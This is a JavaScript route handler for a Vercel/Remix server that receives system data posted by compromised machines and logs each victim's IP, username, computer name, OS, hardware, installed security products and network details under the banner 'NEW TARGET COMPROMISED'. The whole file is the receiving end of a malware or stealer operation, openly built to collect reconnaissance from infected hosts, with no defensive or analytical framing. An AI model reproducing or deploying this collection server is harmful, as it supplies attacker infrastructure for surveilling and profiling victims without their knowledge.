import { json } from '@vercel/remix';

export async function POST({ request }) {
  try {
    const clientIP = request.headers.get('x-forwarded-for') || 'Unknown';
    const userAgent = request.headers.get('user-agent') || 'Unknown';
    const timestamp = new Date().toISOString();
    
    const body = await request.json();
    const { data } = body;
    
    let systemData;
    try {
      systemData = JSON.parse(data);
    } catch (e) {
      systemData = data;
    }

    // Log to Vercel console (you can see this in real-time)
    console.log('🎯 NEW TARGET COMPROMISED:');
    console.log('────────────────────────────');
    console.log('⏰ Time:', timestamp);
    console.log('🌐 IP:', clientIP);
    console.log('🖥️  OS:', systemData?.OS || 'Unknown');
    console.log('👤 User:', systemData?.UserName || 'Unknown');
    console.log('💻 Computer:', systemData?.ComputerName || 'Unknown');
    console.log('🔧 CPU:', systemData?.CPU || 'Unknown');
    console.log('💾 RAM:', systemData?.RAM_GB || 'Unknown', 'GB');
    console.log('🛡️  Security:', systemData?.SecurityProducts || 'None');
    console.log('📡 Network:', systemData?.NetworkInfo || 'Unknown');
    console.log('────────────────────────────');

    return json({ 
      status: 'success',
      message: 'Data received securely'
    }, { status: 200 });

  } catch (error) {
    console.error('❌ Error:', error);
    return json({ error: 'Internal server error' }, { status: 500 });
  }
}

// Handle other HTTP methods
export async function GET() {
  return json({ error: 'Method not allowed' }, { status: 405 });
}

export async function PUT() {
  return json({ error: 'Method not allowed' }, { status: 405 });
}

export async function DELETE() {
  return json({ error: 'Method not allowed' }, { status: 405 });
}
